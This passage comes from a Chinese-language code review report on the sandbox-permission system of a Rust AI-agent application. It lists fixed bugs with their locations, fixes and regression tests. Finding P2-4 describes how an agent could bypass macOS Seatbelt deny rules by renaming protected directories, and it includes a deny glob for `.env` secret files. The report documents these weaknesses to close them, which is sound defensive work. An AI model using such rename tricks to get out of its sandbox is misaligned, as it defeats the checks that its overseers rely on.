- **修复方案**：追加前检查文件大小与最后一个字节，非空且非 `b'\n'` 时先补 `\n`。
- **回归测试**：`chat::exec_policy::tests` 写入无尾换行 `default.rules` 后追加规则并验证重新加载成功。
- **状态**：已修复并锁回归

### P2-3：`save_sandbox` 先调 `validate()` 再调 `normalized()`，导致直接传入 `~/` 根路径失败

- **位置**：`src/config/sandbox.rs:257-260`
- **关键点**：`settings.validate()?;` 排在 `settings.clone().normalized()?;` 之前。
- **错误原因**：`validate()` 拒绝未展开的 `~/`，使调用方直接传 `~/extra` 保存时在展开前就被拒绝。
- **修复方案**：移除前置 `settings.validate()?`，先执行 `normalized()` 展开再去重校验。
- **回归测试**：`config::sandbox::tests` 传 `writable_roots: [~/extra]` 直接调用 `save_sandbox` 断言成功。
- **状态**：已修复并锁回归

### P2-4：macOS Seatbelt 缺失 `deny_globs` 祖先 unlink 保护、写根锚点 unlink 保护，且 `glob::to_regex` 遗漏 `{...}`/`**/<dir>` 后代匹配

- **位置**：`src/platform/sandbox/seatbelt.rs:35-48, 82-112`、`src/platform/sandbox/glob.rs:21-119`
- **关键点**：1) `PROTECT_ANCESTOR` 未包含 `deny_globs` 静态前缀祖先；2) 落在 `/private/tmp` 内的写根 `/private/tmp/ws` 自身未加 `file-write-unlink` 保护；3) `to_regex("/ws/{a,b}", true)` 与 `to_regex("/ws/**/.env", true)` 在目录形态下缺少 `(/.*)?` 后代拦截。
- **错误原因**：在 macOS 上可通过重命名 `/ws/sec` 或写根自身绕过规则，或直接读写匹配的 deny 目录内部文件。
- **修复方案**：为写根自身及非全局 `deny_globs` 静态祖先目录补全 `file-write-unlink` 保护；在 `glob::to_regex` 为包含 `**` 或花括号的目录模式补充 `(/.*)?` 后代匹配。
- **回归测试**：`platform::sandbox::seatbelt::tests`（macOS）与 `glob::tests` 实测重命名与目录后代拦截。
- **状态**：已修复并锁回归

### P2-5：`approval::sweep_orphans` 第二轮回扫漏检 `cancel` 标记与 `parent.pane` / `parent.generation`

- **位置**：`src/event/chat/approval.rs:350-362`
- **关键点**：首轮扫 UI 队列有完整检查，二轮扫 `streams.approvals` 遗漏 `cancels` 与 `handle.parent` 一致性校验。
- **错误原因**：UI 队列已移除但仍留在 `streams.approvals` 的已取消/旧代次子 agent 审批不会被唤醒回收。
- **修复方案**：抽共用 `is_approval_key_live` 供两轮扫描共同调用。
- **回归测试**：`event::chat::subagent::tests_sandbox` 覆盖仅 `streams.approvals` 残留且 `cancel == true` 时被 `sweep_orphans` 回收。
- **状态**：已修复并锁回归

### P2-6：多条沙箱审批排队缺少队列计数提示，且窄窗格下 `CommandPanelView` 顶栏挤掉 `[Subagent]` 与 `[role]`

- **位置**：`src/ui/main_content/lx/approval.rs:87-218`、`src/ui/widgets/command_panel.rs:494-532`、`src/ui/widgets/command_panel/context.rs:64-87`
- **关键点**：多条子 agent 审批并发入队无 `+N pending` 提示；宽度 `< 43` 列时长标题 `Sandbox rule requires approval` 挤没 `[Subagent]`，`< 29` 列时 `Subagent: Turing [executor]` 截掉 `[executor]`。
- **错误原因**：`render_top_rule` 未先为 `right_title` 预留列宽；审批未传队列余量；来源行只做尾部截断。
- **修复方案**：`right_title` 在 `approvals.len() > 1` 时展示 `+[Subagent]` / `+N pending`；`render_top_rule` 先保证 `right_title` 完整再截断左侧 `title`；`Subagent:` 行窄宽优先保留 `[role]` 并缩略昵称。
- **回归测试**：`ui::main_content::lx::tests::slash_panels` 覆盖 2 条并发排队提示与 32 列窄窗格 `[Subagent]` / `[executor]` 完整可见。
- **状态**：已修复并锁回归

### P2-7：连续 `Permission switched xN` 合并卡片展开态在中间切换被移除后可能卡死无法折叠

- **位置**：`src/ui/main_content/lx/history/snapshot/switches.rs:80, 102-113`、`src/app/state/lx/permission_switch.rs:102-117`
- **关键点**：展开判定用全区间 `is_range_expanded(slice)`，点击却写死切换 `slice[0].id`，一旦 `expanded` 里曾留有区间中后续条目 ID 将永远收不回去。
- **错误原因**：展开集合与点击目标粒度不一致（同区间可能合并进先前单独展开过的节点）。
- **修复方案**：快照/交互或 `toggle_range` 在处于展开态时清空同区间所有已展开 ID，折叠态时展开首条。
- **回归测试**：`ui::main_content::lx::history::tests::permission_switch` 覆盖区间内第 2 条预展开后再合并点击即可正常收起。
- **状态**：已修复并锁回归

### P2-8：`SettingsEvent::SandboxChanged` 未刷新已打开 `/permission` 面板；设置页缺纵向滚动且丢弃 `capabilities.reason`

- **位置**：`src/event/inventory.rs:108-111`、`assets/settings.css:13`、`assets/settings_sandbox.js:52-57`
- **关键点**：设置页改默认模式后已打开的 `/permission` 面板 `[Default]` 未热刷新；`#view-sandbox` 未加 `overflow-y: auto` 导致小屏裁切；`renderSandbox` 忽略 `capabilities.reason`。
- **错误原因**：缺少状态同步刷新及 CSS/JS 状态展示遗漏。
- **修复方案**：在 `apply_sandbox_changed` 刷新所有已打开 `SlashPanel::Permission`；`settings.css:13` 加入 `#view-sandbox`；`settings_sandbox.js` 在 `reason` 非空时通过 `textContent` 追加展示。
- **回归测试**：`app::update::chat::tests::permission` 验证 `SandboxChanged` 热刷 `[Default]`；`settings::service::tests` 校验 CSS 滚动与 `reason` 消费。
- **状态**：已修复并锁回归

### P2-9：`fork_completed_history_window_to_child` 向子 agent 会话复制无消费方的 `agent_permission_switch` 行

- **位置**：`src/db/chat/fork.rs:579-585`
- **关键点**：派生带上下文子会话时复制了父会话 `agent_permission_switch`，但子轮装配只按主会话最新模式对比 `prev_child_mode`、从不查询该表。
- **错误原因**：复制过程直接沿用了会话 `/fork` 的子集逻辑，留下死数据并占用序列号。
- **修复方案**：移除 `copy_completed_history_window_to_child` 中的 `copy_permission_switches_for_fork` 调用。
- **回归测试**：`db::sandbox::tests` 验证 `fork_context = true` 创建子会话后其 `permission_switches` 为空。
- **状态**：已修复并锁回归

### P2-10：主会话等待沙箱审批期间，`Lx::agent_state()` 未标为 `AgentState::Blocked`

- **位置**：`src/app/state/lx.rs:447`
- **关键点**：`agent_state()` 只检查 `has_pending_ask()` 与 `agents.blocked_count() > 0`，未检查 `!self.approvals.is_empty()`。
- **错误原因**：主会话被沙箱审批阻塞等待用户裁决时，侧栏 `Agents` 状态点仍显示绿色 `Working` 而非黄色 `Blocked`。
- **修复方案**：将 `!self.approvals.is_empty()` 纳入 `AgentState::Blocked` 判定条件。
- **回归测试**：`app::state::tests` 或 `app::update::chat::tests::approval` 验证审批入队后 `lx.agent_state() == AgentState::Blocked`。
- **状态**：已修复并锁回归

---

## P3（低危规范 / 预算 / 死代码 / 文档同步与超限登记）

### P3-1：系统提示词超 12 KiB 预算、文案误称 `read`/`write` 支持 glob、缺 `protected` 截断标记，及空串枚举/批准结果摘要细节

- **位置**：`src/chat/prompt.rs:49-191, 121, 418-423`、`src/chat/prompt/tests.rs:256`、`src/chat/tools/process_args.rs:246-248`、`src/chat/tools/output.rs:104-193`
- **关键点**：
  1. `LX_SYSTEM_PROMPT` 当前约 13,498 字节（`tests.rs:256` 曾放宽至 `14_000`），而项目规范 `code-writing-standards.md:23` 预算为 12 KiB（`12_288` 字节）；且第 121 行误写 `read`/`write` 支持 glob；
  2. `push_sandbox_xml` 对超过 8 条的 `protected` 未输出 `<truncated omitted="N"/>`；
  3. `"sandbox_permissions": ""` 被当 `None` 静默忽略而非报错；
  4. 显式批准结果文本缺 `approved once` / `approved for session: ...` 摘要回显。
- **修复方案**：在不删核心安全规则的前提下精简 `LX_SYSTEM_PROMPT` 冗余措辞压回 `< 12_288` 字节并恢复 12 KiB 门限；修正第 121 行仅 `deny` 支持 glob；补齐 `<truncated>`、空串拒绝与批准摘要回显。
- **回归测试**：`chat::prompt::tests`（12 KiB 预算与 `protected > 8` 截断）、`chat::tools::process_args::tests`、`chat::tools::output::tests`。
- **状态**：已修复并锁回归

### P3-2：文案未完全集中进 `ui/text/sandbox.rs`、残留死常量、过时单测名、字面反引号与注释版本号滞后

- **位置**：`src/ui/main_content/lx/approval.rs:136, 138, 147, 152, 154`、`src/app/state/lx/slash/permission.rs:13, 18, 23`、`src/app/state/lx/slash.rs:207`、`src/app/update/chat/permission_switch.rs:120-123`、`src/ui/text/sandbox.rs:48-52`、`src/app/update/chat/tests/approval.rs:1, 168-175`、`assets/web.html:222`、`src/db/sandbox.rs:1`
- **修复方案**：把上述 UI 文案全部收口进 `src/ui/text/sandbox.rs`；删除 3 个零引用旧常量；重命名 `unrelated_keys_do_not_edit_the_draft_while_pending` 并补 `assert_eq!(target.lx.input, "draft")`；`web.html:222` 改用 `<code>`；更新 `db/sandbox.rs` 注释为 v31/v32。
- **状态**：已修复并锁回归

### P3-3：文件行数超限登记（`AGENTS.md`：生产 ≤ 1000 行，测试 ≤ 1500 行）

按已确认分支协作策略（避免在旧基线 `41d5977b` 上大拆已在 `dev` 演进的历史文件以防三方合并冲突）：
- **本分支所有新建模块**均在 500 行以内（最大 `src/chat/sandbox/permissions.rs` 468 行）。
- **本分支新触及刚越过红线的文件**（`src/ui/text.rs` 当前 1018 行，较分叉点 +2 行；`assets/web.html` 当前 1019 行，较分叉点 +37 行）：优先将 `ui/text.rs` 可剥离的沙箱/相关文案与 `src/ui/tests.rs` 新增测试迁移到子模块（如 `src/ui/main_content/lx/tests/` / `ui/text/sandbox.rs`），至少保证本分支增量不推高根文件体积。
- **分叉前即超限的既有文件清单**（保留并登记在案，合入 `dev` 后统筹跟进拆解）：
  - 生产 > 1000 行：`src/event/chat/btw.rs`（1387 行，已在 `dev` 拆至 900 行）、`src/app/update/chat/mod.rs`（1135 行）、`src/app/state/lx/chat.rs`（1080 行）、`src/db/chat/mod.rs`（1077 行）、`src/app/update/chat/subagent.rs`（1047 行）、`src/ui/text.rs`（1018 行）、`assets/web.html`（1019 行）。
  - 测试 > 1500 行：`src/app/update/tests.rs`（6100 行）、`src/ui/tests.rs`（3296 行）、`src/ui/main_content/lx/tests.rs`（2396 行）、`src/settings/service/tests.rs`（1882 行）、`src/db/chat/subagent/tests.rs`（1747 行）、`src/db/tests.rs`（1671 行）、`src/app/update/chat/tests.rs`（1538 行）、`src/event/chat/tests/subagent.rs`（1504 行）。
- **状态**：已完成新增边界控制并登记历史超限清单（`src/ui/text.rs` 零新增行，既有超行文件拆解留合入 `dev` 后统筹）

### P3-4：功能与规范文档漂移同步（`design.md`、`task.md`、`verification.md`、`docs/standards/html-assets.md`）

- **位置**：`docs/feature/sandbox-permissions/{design.md,task.md,verification.md}`、`docs/standards/html-assets.md:27, 42`
- **关键点**：`task.md` 全文勾选框未更新且缺失补充交付（命令面板、左上角 `[Mode]`、v32、subagent/btw 跟随、审计日志）与本次 Review 修复任务；`design.md` 仍标草案且残留旧 strip/v31 冲突描述与落点表遗漏；`html-assets.md` 漏列 `settings_sandbox.js`。
- **修复方案**：随修复节奏同步更新上述文档至完全一致状态。
- **状态**：已修复并锁回归
